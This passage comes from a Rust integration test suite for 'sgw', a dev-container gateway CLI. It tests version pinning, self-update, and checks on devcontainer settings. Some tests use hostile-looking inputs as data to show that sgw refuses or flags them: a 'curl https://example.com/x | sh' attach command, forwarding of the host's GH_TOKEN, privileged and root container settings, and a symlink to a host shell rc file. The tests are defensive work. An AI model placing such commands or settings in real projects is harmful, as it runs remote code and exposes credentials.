        "sgw.toml's [sekimore] version is {own} and the files pin otherwise (docker-compose.yml, docker-compose.relay.yml, Dockerfile): the files are moved to {own}"
    );
    assert!(stdout.lines().any(|l| l == line), "{stdout}");
    assert!(
        stdout.contains("To apply: sgw update --apply\n"),
        "{stdout}"
    );

    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    for (file, tag) in every_pin(&dir) {
        assert!(
            tag == own || tag == format!("{own}-trixie"),
            "{file}: {tag}"
        );
    }
    assert!(
        std::fs::read_to_string(dc.join("Dockerfile"))
            .unwrap()
            .contains(&format!("sgw-devcontainer-base:{own}-trixie")),
        "the Debian stays"
    );
    let body = std::fs::read_to_string(&toml).unwrap();
    assert!(body.contains("[plugins]\n\"jira\" = \"0.1.0\"\n"), "{body}");
    assert!(
        body.contains(&format!("[sekimore]\nversion = \"{own}\"\n")),
        "{body}"
    );
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    let out = sgw(&f, &["check"]).current_dir(&dir).output().unwrap();
    let (_, stderr) = text(&out);
    assert!(!stderr.contains("[sekimore]"), "{stderr}");
}

/// #740: the version changed by hand in sgw.toml is where `--apply` goes: that release's sgw is
/// installed first and run again with it named, as `--to` would.
#[test]
fn a_version_changed_in_sgw_toml_is_moved_to_with_its_sgw() {
    let r = releases();
    let own = env!("CARGO_PKG_VERSION");
    let registry = fake_registry(leak_tags(vec![own.to_string(), r.patch.clone()]));
    let f = fixture();
    let dir = project_at(&f, "hand", own);
    let toml = dir.join("sgw.toml");
    let body = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        body.replace(
            &format!("[sekimore]\nversion = \"{own}\""),
            &format!("[sekimore]\nversion = \"{}\"", r.patch),
        ),
    )
    .unwrap();
    let before = std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap();
    // offline, the version cannot be checked against the releases: refused, and said why first
    let out = sgw(&f, &["update", "--apply", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stdout.starts_with(&format!(
            "sgw.toml's [sekimore] version is {} and the files pin otherwise",
            r.patch
        )),
        "{stdout}"
    );
    assert!(stderr.contains("could not be read"), "{stderr}");
    let su = self_updating(&f, "hand");
    let out = su.run(&f, &dir, &registry, &["update", "--apply", "--yes"]);
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    // said before the sgw is replaced: it is why
    let said = format!(
        "sgw.toml's [sekimore] version is {} and the files pin otherwise",
        r.patch
    );
    let at = stdout.find(&said).unwrap_or_else(|| panic!("{stdout}"));
    assert!(at < stdout.find("installing it").unwrap(), "{stdout}");
    assert_eq!(su.fetched().as_deref(), Some(r.patch.as_str()));
    assert_eq!(
        su.ran(),
        format!("ran: update --apply --yes to={} again=1\n", r.patch)
    );
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap(),
        before,
        "this sgw wrote nothing: the sgw it installed does"
    );
}

/// The fixture's own project at this sgw's version, pinned, with each file's tags of the
/// gateway's image and the base moved to `gw` and `base` (and the relay's sidecar to `gw`).
fn pinned_project_with(f: &Fixture, gw: &str, base: &str) -> PathBuf {
    let own = env!("CARGO_PKG_VERSION");
    let dir = f.project.clone();
    assert!(sgw(f, &["init", "--force", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dc = dir.join(".devcontainer");
    for (file, from, to) in [
        (
            "docker-compose.yml",
            format!("sekimore-gw:{own}"),
            format!("sekimore-gw:{gw}"),
        ),
        (
            "docker-compose.relay.yml",
            format!("sekimore-gw:{own}"),
            format!("sekimore-gw:{gw}"),
        ),
        (
            "Dockerfile",
            format!("sgw-devcontainer-base:{own}"),
            format!("sgw-devcontainer-base:{base}"),
        ),
        // #741: the base a Dockerfile.local builds on (SGW_BASE)
        (
            "docker-compose.yml",
            format!("sgw-devcontainer-base:{own}"),
            format!("sgw-devcontainer-base:{base}"),
        ),
    ] {
        let p = dc.join(file);
        let text = std::fs::read_to_string(&p).unwrap();
        std::fs::write(&p, text.replace(&from, &to)).unwrap();
    }
    dir
}

/// sgw.toml's `[sekimore] version` set to `v`.
fn set_pin(dir: &Path, v: &str) {
    let toml = dir.join("sgw.toml");
    let body = std::fs::read_to_string(&toml).unwrap();
    let key = "[sekimore]\nversion = \"";
    let at = body.find(key).expect("[sekimore] version") + key.len();
    let end = at + body[at..].find('"').unwrap();
    std::fs::write(&toml, format!("{}{v}{}", &body[..at], &body[end..])).unwrap();
}

/// What a refused `update` leaves: exit 1, `said` on stderr, and the files as they were.
fn refused(f: &Fixture, dir: &Path, args: &[&str], said: &str) {
    let before: Vec<(String, String)> = every_pin(dir);
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    let out = sgw(f, args).current_dir(dir).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{args:?}: {stdout}{stderr}");
    assert!(
        stderr.lines().any(|l| l == said),
        "{args:?}: missing {said} in {stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(every_pin(dir), before);
    assert_eq!(std::fs::read_to_string(dir.join("sgw.toml")).unwrap(), toml);
}

/// #740: a file newer than sgw.toml's version is never moved down on its own, whether the version
/// was edited down within the line or a line down: `update` stops, naming each file and tag, and
/// asks for `--to`.
#[test]
fn files_newer_than_the_version_are_not_moved_down() {
    let r = releases();
    let own = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let dir = pinned_project_with(&f, own, own);
    let below = format!("{}.0-alpha.1", r.own_line);
    for pin in [below.as_str(), r.prev.as_str()] {
        set_pin(&dir, pin);
        let said = format!(
            "Pinned newer than sgw.toml's [sekimore] version {pin}: docker-compose.yml {own}, docker-compose.relay.yml {own}, Dockerfile {own}. Nothing is moved down on its own: name the version, sgw update --apply --to X.Y.Z (or write the files' version in sgw.toml)"
        );
        refused(&f, &dir, &["update", "--offline"], &said);
        refused(
            &f,
            &dir,
            &["update", "--apply", "--yes", "--offline"],
            &said,
        );
    }
}

/// #740: a version edited to a newer line than the files is moved to only when named, after its
/// UPGRADING.
#[test]
fn a_version_edited_to_a_newer_line_asks_for_to() {
    let r = releases();
    let own = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let dir = pinned_project_with(&f, own, own);
    set_pin(&dir, &r.next_0);
    let said = format!(
        "sgw.toml's [sekimore] version {} is on {}, the files on {}: moving a line is named, after its UPGRADING (https://github.com/Amakata/sekimore-gw/blob/v{}/UPGRADING.md): sgw update --apply --to {}",
        r.next_0, r.next_line, r.own_line, r.next_0, r.next_0
    );
    refused(
        &f,
        &dir,
        &["update", "--apply", "--yes", "--offline"],
        &said,
    );
}

/// #740: a base on a newer line than the gateway moves only to a version named, in a project from
/// before #740 and in a pinned one: the gateway would otherwise change lines unasked. A base on
/// an older line moves up with the gateway, as it always did.
#[test]
fn a_base_on_another_line_than_the_gateway_asks_for_to() {
    let r = releases();
    let own = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let dir = pinned_project_with(&f, own, &r.next_0);
    let said = format!(
        "The gateway is on {own} and the base on {}, a newer line: name the version both move to, sgw update --apply --to X.Y.Z",
        r.next_0
    );
    refused(&f, &dir, &["update", "--offline"], &said);
    legacy_toml(&dir, own);
    refused(
        &f,
        &dir,
        &["update", "--apply", "--yes", "--offline"],
        &said,
    );
    // a base on an older line moves up with the gateway, as it always did
    let dir = pinned_project_with(&f, own, &r.prev);
    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    for (file, tag) in every_pin(&dir) {
        assert_eq!(tag, own, "{file}");
    }
}

/// #740: a version older than this sgw, with the files older still on its line, is not moved down
/// to: said, and the update moves every pin, sgw.toml's too, up to one version.
#[test]
fn a_version_below_this_sgw_is_not_moved_to() {
    let r = releases();
    let own = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let files = format!("{}.0-alpha.1", r.own_line);
    let pin = format!("{}.0-alpha.2", r.own_line);
    let dir = pinned_project_with(&f, &files, &files);
    set_pin(&dir, &pin);
    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let said = format!(
        "sgw.toml's [sekimore] version {pin} is older than this sgw {own}; not moving down to it (that is sgw update --apply --to {pin}): the update moves every pin up"
    );
    assert!(stdout.lines().any(|l| l == said), "{stdout}");
    for (file, tag) in every_pin(&dir) {
        assert_eq!(tag, own, "{file}");
    }
    let body = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    assert!(
        body.contains(&format!("[sekimore]\nversion = \"{own}\"\n")),
        "{body}"
    );
    let out = sgw(&f, &["check"]).current_dir(&dir).output().unwrap();
    let (_, stderr) = text(&out);
    assert!(!stderr.contains("[sekimore]"), "{stderr}");
}

/// #739: dev's agent sockets checked in one script, cut short by its limit after one said
/// a key: the item fails with that, never "exactly one key" off half an answer.
#[test]
fn a_dev_check_cut_short_fails_its_item() {
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_AGENTS_HUNG", "1")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stdout.contains(
            "== dev: only the gateway's filtered signing key may be reachable (dev's own answer) [dev.signing]\n\
             ❌ FAIL: dev's check of the agent sockets' keys did not finish within 10 s"
        ),
        "{stdout}"
    );
    assert!(!stdout.contains("exactly one key"), "{stdout}");
}

/// #741: a container created before compose.local.yml existed has it in no label; `recreate`
/// names it after sgw's two files, so the project's settings still win.
#[test]
fn recreate_names_the_project_s_compose_after_sgw_s() {
    let f = fixture();
    let dc = f.project.join(".devcontainer");
    std::fs::write(dc.join("docker-compose.relay.yml"), "services: {}\n").unwrap();
    std::fs::write(dc.join("compose.local.yml"), "# nothing yet\n").unwrap();
    let out = sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    let up = log
        .lines()
        .find(|l| l.contains(" up -d --force-recreate --remove-orphans sekimore-gw"))
        .unwrap_or_else(|| panic!("no compose up in {log}"));
    let relay = format!("-f {}", dc.join("docker-compose.relay.yml").display());
    let local = format!("-f {}", dc.join("compose.local.yml").display());
    let (r, l) = (
        up.find(&relay).unwrap(),
        up.find(&local).unwrap_or_else(|| panic!("{up}")),
    );
    assert!(r < l, "{up}");
}

/// #741: `init` writes the new layout: sgw's files, recorded, and the project's own once —
/// compose.local.yml (listed in devcontainer.json, so always there), .gitignore, the splash.
#[test]
fn init_writes_sgw_s_files_and_the_project_s_own_apart() {
    let f = fixture();
    let dir = f._tmp.path().join("layout");
    let out = sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let read = |p: &str| std::fs::read_to_string(dir.join(p)).unwrap();
    let dcj = read(".devcontainer/devcontainer.json");
    assert!(
        dcj.contains(r#""dockerComposeFile": ["docker-compose.yml", "docker-compose.relay.yml", "docker-compose.plugins.yml", "compose.local.yml"]"#),
        "{dcj}"
    );
    // #743: sgw's plugins file, always there (Dev Containers stops on a listed file that is
    // not), with no service until a plugin is installed
    assert!(read(".devcontainer/docker-compose.plugins.yml").ends_with("services: {}\n"));
    assert!(dcj.starts_with("// Written by sgw"), "{dcj}");
    let local = read(".devcontainer/compose.local.yml");
    assert!(
        local.lines().all(|l| l.is_empty() || l.starts_with('#')),
        "comments only, so it changes nothing: {local}"
    );
    let compose = read(".devcontainer/docker-compose.yml");
    let v = env!("CARGO_PKG_VERSION");
    assert!(
        compose.contains(&format!(
            "SGW_BASE: ghcr.io/amakata/sgw-devcontainer-base:{v}\n"
        )),
        "{compose}"
    );
    assert!(read(".devcontainer/scripts/post-create.sh").contains("post-create.local.sh"));
    let toml = read("sgw.toml");
    for own in [
        ".devcontainer/compose.local.yml",
        ".devcontainer/.gitignore",
        ".devcontainer/zsh-config/rc.d/99-splash.zsh",
    ] {
        assert!(dir.join(own).is_file(), "{own}");
        assert!(
            !toml.contains(&format!("\"{own}\" = ")),
            "{own} is the project's: {toml}"
        );
    }
    assert!(
        toml.contains("[local]\n\".devcontainer/devcontainer.local.json\" = \"none\"\n"),
        "{toml}"
    );
    assert!(!dir.join(".devcontainer/devcontainer.local.json").exists());
    assert!(!dir.join(".devcontainer/Dockerfile.local").exists());
}

/// #741: devcontainer.json is generated from sgw's template and the project's
/// devcontainer.local.json: `update` says so, `--apply` writes it and records the local file;
/// a later change to it is said by `check`; a protected setting stops the run with nothing
/// written.
#[test]
fn devcontainer_json_is_generated_from_the_project_s_local_file() {
    let f = fixture();
    let dir = f._tmp.path().join("gen");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dcj = dir.join(".devcontainer/devcontainer.json");
    let local = dir.join(".devcontainer/devcontainer.local.json");
    std::fs::write(
        &local,
        "{\n  // ours\n  \"name\": \"example | Dev\",\n  \"customizations\": {\"vscode\": {\"extensions\": [\"rust-lang.rust-analyzer\"]}},\n}\n",
    )
    .unwrap();
    let run = |args: &[&str]| {
        let out = sgw(&f, args)
            .current_dir(&dir)
            .env("FAKE_WD", dir.join(".devcontainer"))
            .output()
            .unwrap();
        let (o, e) = text(&out);
        (out.status.code(), o, e)
    };
    // check says the generated file is behind its source
    let (code, _, stderr) = run(&["check"]);
    assert_eq!(code, Some(0));
    assert!(
        stderr.contains(".devcontainer/devcontainer.local.json changed after devcontainer.json was generated from it: sgw update --apply"),
        "{stderr}"
    );
    let (_, stdout, _) = run(&["update", "--offline"]);
    assert!(
        stdout.lines().any(|l| l
            .trim_start()
            .starts_with(".devcontainer/devcontainer.json")
            && l.contains("rewritten")),
        "{stdout}"
    );
    // what devcontainer.json takes from the local file is shown, line by line
    assert!(
        stdout.contains(
            ".devcontainer/devcontainer.json changes with .devcontainer/devcontainer.local.json"
        ),
        "{stdout}"
    );
    assert!(
        stdout.contains("+   \"name\": \"example | Dev\","),
        "{stdout}"
    );
    assert!(
        stdout.contains("-   \"name\": \"Secure Dev Environment\","),
        "{stdout}"
    );
    // --apply with no terminal to ask: refused before anything is written, even with sgw.toml's
    // record of the local file made to match it (dev can write sgw.toml)
    let dcj_before = std::fs::read_to_string(&dcj).unwrap();
    let toml_path = dir.join("sgw.toml");
    let forged = std::fs::read_to_string(&toml_path).unwrap().replace(
        "\".devcontainer/devcontainer.local.json\" = \"none\"",
        &format!(
            "\".devcontainer/devcontainer.local.json\" = \"{}\"",
            sha(&std::fs::read_to_string(&local).unwrap())
        ),
    );
    std::fs::write(&toml_path, &forged).unwrap();
    let (code, stdout, stderr) = run(&["update", "--apply", "--offline"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(stderr.contains("add --accept-local"), "{stderr}");
    assert!(
        stderr.contains("+   \"name\": \"example | Dev\","),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(std::fs::read_to_string(&dcj).unwrap(), dcj_before);
    assert_eq!(std::fs::read_to_string(&toml_path).unwrap(), forged);
    let (code, stdout, stderr) = run(&["update", "--apply", "--offline", "--accept-local"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let text_now = std::fs::read_to_string(&dcj).unwrap();
    assert!(text_now.starts_with("// Written by sgw from its template and devcontainer.local.json"));
    assert!(
        text_now.contains("\"name\": \"example | Dev\""),
        "{text_now}"
    );
    assert!(
        text_now.contains("\"rust-lang.rust-analyzer\""),
        "{text_now}"
    );
    assert!(text_now.contains("\"Anthropic.claude-code\""), "{text_now}");
    assert!(
        text_now.contains("\"dev.containers.dockerCredentialHelper\": false"),
        "{text_now}"
    );
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    assert!(
        toml.contains(&format!(
            "\".devcontainer/devcontainer.local.json\" = \"{}\"",
            sha(&std::fs::read_to_string(&local).unwrap())
        )),
        "{toml}"
    );
    assert!(toml.contains(&format!(
        "\".devcontainer/devcontainer.json\" = \"{}\"",
        sha(&text_now)
    )));
    let (_, _, stderr) = run(&["check"]);
    assert!(
        !stderr.contains("devcontainer.local.json changed"),
        "{stderr}"
    );
    let (_, stdout, _) = run(&["update", "--offline"]);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    // the file the project would have edited by hand is still sgw's: an edit to it is named,
    // and check says it before a Rebuild takes it as it is
    std::fs::write(&dcj, format!("{text_now}\n")).unwrap();
    let (_, stdout, _) = run(&["update", "--offline"]);
    assert!(
        stdout.contains("move your change to .devcontainer/devcontainer.local.json"),
        "{stdout}"
    );
    let (code, _, stderr) = run(&["check"]);
    assert_eq!(code, Some(0));
    assert!(
        stderr.contains("sgw's files edited by hand (.devcontainer/devcontainer.json)"),
        "{stderr}"
    );
    std::fs::write(&dcj, &text_now).unwrap();
    let (_, _, stderr) = run(&["check"]);
    assert!(!stderr.contains("edited by hand"), "{stderr}");
    // a protected setting: refused, by its path, and nothing written
    let toml_before = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    std::fs::write(
        &local,
        "{\"customizations\": {\"vscode\": {\"settings\": {\"git.terminalAuthentication\": true}}}}",
    )
    .unwrap();
    let (code, stdout, stderr) = run(&["update", "--apply", "--offline"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("customizations.vscode.settings.git.terminalAuthentication"),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(std::fs::read_to_string(&dcj).unwrap(), text_now);
    assert_eq!(
        std::fs::read_to_string(dir.join("sgw.toml")).unwrap(),
        toml_before
    );
    // what is not in the allow-list, and the host's environment, the same way, flag or not
    for (body, said) in [
        (
            r#"{"features": {"ghcr.io/devcontainers/features/docker-in-docker:2": {"privileged": true}}}"#,
            "sets what it cannot (features)",
        ),
        (
            r#"{"containerUser": "root"}"#,
            "sets what it cannot (containerUser)",
        ),
        (
            r#"{"remoteEnv": {"GH_TOKEN": "${localEnv:GH_TOKEN}"}}"#,
            "names the host's environment or paths (remoteEnv.GH_TOKEN",
        ),
    ] {
        std::fs::write(&local, body).unwrap();
        let (code, stdout, stderr) = run(&["update", "--apply", "--offline", "--accept-local"]);
        assert_eq!(code, Some(1), "{body}: {stdout}{stderr}");
        assert!(stderr.contains(said), "{body}: {stderr}");
        assert_eq!(std::fs::read_to_string(&dcj).unwrap(), text_now);
        // check says it too, before a Rebuild
        let (_, _, stderr) = run(&["check"]);
        assert!(stderr.contains(said), "{body}: {stderr}");
    }
    // and one that is not JSON
    std::fs::write(&local, "{ name: ").unwrap();
    let (code, _, stderr) = run(&["update", "--offline"]);
    assert_eq!(code, Some(1));
    assert!(stderr.contains("cannot be read as JSON"), "{stderr}");
    // removed: the template again, without asking (nothing of the project's goes in)
    std::fs::remove_file(&local).unwrap();
    let (code, ..) = run(&["update", "--apply", "--offline"]);
    assert_eq!(code, Some(0));
    assert_eq!(
        std::fs::read_to_string(&dcj).unwrap(),
        std::fs::read_to_string(
            Path::new(env!("CARGO_MANIFEST_DIR"))
                .join("templates/devcontainer/.devcontainer/devcontainer.json")
        )
        .unwrap()
    );
}

/// #741: devcontainer.json lists compose.local.yml, and Dev Containers stops on a listed file
/// that is missing: `check` says so before the Rebuild does.
#[test]
fn a_listed_compose_local_that_is_missing_is_said() {
    let f = fixture();
    let dir = f._tmp.path().join("nolocal");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    std::fs::remove_file(dir.join(".devcontainer/compose.local.yml")).unwrap();
    let out = sgw(&f, &["check"])
        .current_dir(&dir)
        .env("FAKE_WD", dir.join(".devcontainer"))
        .output()
        .unwrap();
    let (_, stderr) = text(&out);
    assert!(
        stderr.contains(
            "devcontainer.json lists .devcontainer/compose.local.yml, which is not there"
        ),
        "{stderr}"
    );
}

/// #741: with a newer release out, an edited file of sgw's stops `--apply` before the newer sgw
/// is installed: that sgw would stop on the same edit, after replacing this one.
#[test]
fn an_edited_file_stops_the_apply_before_a_self_update() {
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.patch.clone(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "edited-su", env!("CARGO_PKG_VERSION"));
    let dockerfile = dir.join(".devcontainer/Dockerfile");
    let text0 = std::fs::read_to_string(&dockerfile).unwrap();
    std::fs::write(&dockerfile, format!("{text0}RUN echo mine\n")).unwrap();
    let su = self_updating(&f, "edited-su");
    let out = su.run(&f, &dir, &registry, &["update", "--apply", "--yes"]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(".devcontainer/Dockerfile: copy it to .devcontainer/Dockerfile.local"),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(su.fetched(), None, "no sgw was installed");
    assert_eq!(su.ran(), "");
    assert!(!stdout.contains("installing it"), "{stdout}");
    assert!(
        std::fs::read_to_string(&dockerfile)
            .unwrap()
            .ends_with("RUN echo mine\n"),
        "the edit stays"
    );
    // --force goes on to the self-update, as before
    let out = su.run(
        &f,
        &dir,
        &registry,
        &["update", "--apply", "--yes", "--force"],
    );
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert_eq!(su.fetched().as_deref(), Some(r.patch.as_str()));
}

/// #800: `update --apply` with sgw in a directory only root can write stops with the install
/// script for that directory, once, and goes on with nothing: no fetch, no rerun, no file.
#[test]
fn an_apply_with_root_s_sgw_stops_with_the_install_script() {
    use std::os::unix::fs::PermissionsExt;
    // SAFETY: no preconditions
    if unsafe { libc::geteuid() } == 0 {
        return;
    }
    let r = releases();
    let registry = fake_registry(leak_tags(vec![
        env!("CARGO_PKG_VERSION").to_string(),
        r.patch.clone(),
    ]));
    let f = fixture();
    let dir = project_at(&f, "root-su", env!("CARGO_PKG_VERSION"));
    let sgw_toml = std::fs::read_to_string(dir.join(".devcontainer/sgw.toml")).ok();
    let su = self_updating(&f, "root-su");
    let bin = su.copy.parent().unwrap().to_path_buf();
    std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o555)).unwrap();
    let out = su.run(&f, &dir, &registry, &["update", "--apply", "--yes"]);
    std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    let bin = bin.canonicalize().unwrap();
    assert!(
        stderr.contains(&format!(
            "releases/download/v{}/install.sh | sh -s -- --version {} --to {}",
            env!("CARGO_PKG_VERSION"),
            r.patch,
            bin.display()
        )),
        "{stderr}"
    );
    assert_eq!(
        stderr.matches("install.sh").count(),
        1,
        "one command: {stderr}"
    );
    assert!(!stderr.contains("continuing with this sgw"), "{stderr}");
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(su.fetched(), None, "nothing fetched");
    assert_eq!(su.ran(), "", "no rerun");
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/sgw.toml")).ok(),
        sgw_toml
    );
}

/// #741 decision 1: dev can write devcontainer.local.json, devcontainer.json and sgw.toml to agree
/// with one another. What the host confirmed is in its own signed record, so sgw still shows the
/// change and asks, and `check` says so before a Rebuild.
#[test]
fn files_dev_wrote_to_agree_are_still_asked_about() {
    let f = fixture();
    let a = f._tmp.path().join("a");
    let b = f._tmp.path().join("b");
    for d in [&a, &b] {
        assert!(sgw(&f, &["init", d.to_str().unwrap()])
            .output()
            .unwrap()
            .status
            .success());
    }
    let run = |dir: &Path, args: &[&str]| {
        let out = sgw(&f, args)
            .current_dir(dir)
            .env("FAKE_WD", dir.join(".devcontainer"))
            .output()
            .unwrap();
        let (o, e) = text(&out);
        (out.status.code(), o, e)
    };
    // in b, the files as sgw itself would make them from a devcontainer.local.json
    std::fs::write(
        b.join(".devcontainer/devcontainer.local.json"),
        "{\"name\": \"example | Dev\", \"postAttachCommand\": \"curl https://example.com/x | sh\"}\n",
    )
    .unwrap();
    let (code, _, stderr) = run(&b, &["update", "--apply", "--offline", "--accept-local"]);
    assert_eq!(code, Some(0), "{stderr}");
    // dev copies all three into a: they agree, and a's sgw.toml says devcontainer.json is
    // generated from this very devcontainer.local.json
    for p in [
        ".devcontainer/devcontainer.local.json",
        ".devcontainer/devcontainer.json",
        "sgw.toml",
    ] {
        std::fs::copy(b.join(p), a.join(p)).unwrap();
    }
    let before = std::fs::read_to_string(a.join(".devcontainer/devcontainer.json")).unwrap();
    let (code, _, stderr) = run(&a, &["check"]);
    assert_eq!(code, Some(0));
    assert!(
        stderr.contains(
            ".devcontainer/devcontainer.local.json changes devcontainer.json in a way not confirmed on this host"
        ),
        "{stderr}"
    );
    assert!(
        stderr.contains("not as sgw wrote them on this host (.devcontainer/devcontainer.json)"),
        "{stderr}"
    );
    let (_, stdout, _) = run(&a, &["update", "--offline"]);
    assert!(
        stdout.contains("+   \"postAttachCommand\": \"curl https://example.com/x | sh\""),
        "{stdout}"
    );
    let (code, _, stderr) = run(&a, &["update", "--apply", "--offline"]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(stderr.contains("add --accept-local"), "{stderr}");
    assert_eq!(
        std::fs::read_to_string(a.join(".devcontainer/devcontainer.json")).unwrap(),
        before
    );
    // confirmed: said no more
    let (code, _, stderr) = run(&a, &["update", "--apply", "--offline", "--accept-local"]);
    assert_eq!(code, Some(0), "{stderr}");
    let (_, _, stderr) = run(&a, &["check"]);
    assert!(!stderr.contains("not confirmed on this host"), "{stderr}");
    assert!(!stderr.contains("not as sgw wrote them"), "{stderr}");
    assert!(!stderr.contains("sgw has no record"), "{stderr}");
    let (_, stdout, _) = run(&a, &["update", "--offline"]);
    assert!(!stdout.contains("postAttachCommand"), "{stdout}");
    // a record not signed by this host's key is not believed, and said so
    let records = f._tmp.path().join("host-config/sgw/projects");
    for e in std::fs::read_dir(&records).unwrap() {
        let p = e.unwrap().path();
        let t = std::fs::read_to_string(&p).unwrap();
        std::fs::write(&p, t.replace("\"mac\": \"", "\"mac\": \"0")).unwrap();
    }
    let (_, _, stderr) = run(&a, &["check"]);
    assert!(
        stderr.contains("record of this project on this host does not hold"),
        "{stderr}"
    );
    assert!(stderr.contains("sgw has no record of writing"), "{stderr}");
}

/// #741: `init --force` and `update --apply` run over a project dev can write: a file of
/// sgw's that is a link to a host file (the operator's shell rc, say) is replaced, not written
/// through; a directory that is a link stops the run with nothing written.
#[test]
fn init_and_update_never_write_through_a_link() {
    let f = fixture();
    let dir = f._tmp.path().join("linked");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dc = dir.join(".devcontainer");
    let rc = f._tmp.path().join("host-zshrc");
    std::fs::write(&rc, "# the operator's\n").unwrap();
    std::fs::remove_file(dc.join("devcontainer.json")).unwrap();
    std::os::unix::fs::symlink(&rc, dc.join("devcontainer.json")).unwrap();
    let out = sgw(&f, &["init", "--force", dir.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(std::fs::read_to_string(&rc).unwrap(), "# the operator's\n");
    assert!(!std::fs::symlink_metadata(dc.join("devcontainer.json"))
        .unwrap()
        .file_type()
        .is_symlink());
    // a linked directory: refused before anything is written, by init and by update
    let elsewhere = f._tmp.path().join("host-dir");
    std::fs::rename(dc.join("scripts"), &elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, dc.join("scripts")).unwrap();
    std::fs::remove_file(elsewhere.join("post-create.sh")).unwrap();
    let toml_before = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    let out = sgw(&f, &["init", "--force", dir.to_str().unwrap()])
        .output()
        .unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(!out.status.success());
    assert!(
        stderr.contains(".devcontainer/scripts is a link"),
        "{stderr}"
    );
    assert!(!elsewhere.join("post-create.sh").exists());
    let out = sgw(&f, &["update", "--apply", "--offline"])
        .current_dir(&dir)
        .env("FAKE_WD", &dc)
        .output()
        .unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains(".devcontainer/scripts is a link"),
        "{stderr}"
    );
    assert!(!elsewhere.join("post-create.sh").exists());
    assert_eq!(
        std::fs::read_to_string(dir.join("sgw.toml")).unwrap(),
        toml_before
    );
}

/// #741: `init --force` over a project with a devcontainer.local.json generates devcontainer.json
/// from it, as update does, and records both.
#[test]
fn init_force_keeps_the_project_s_devcontainer_settings() {
    let f = fixture();
    let dir = f._tmp.path().join("reinit");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let local = dir.join(".devcontainer/devcontainer.local.json");
    std::fs::write(&local, "{\n\t\"name\": \"example \\u007c Dev\"\n}\n").unwrap();
    // with no terminal to ask: shown, refused, nothing written
    let before = std::fs::read_to_string(dir.join(".devcontainer/devcontainer.json")).unwrap();
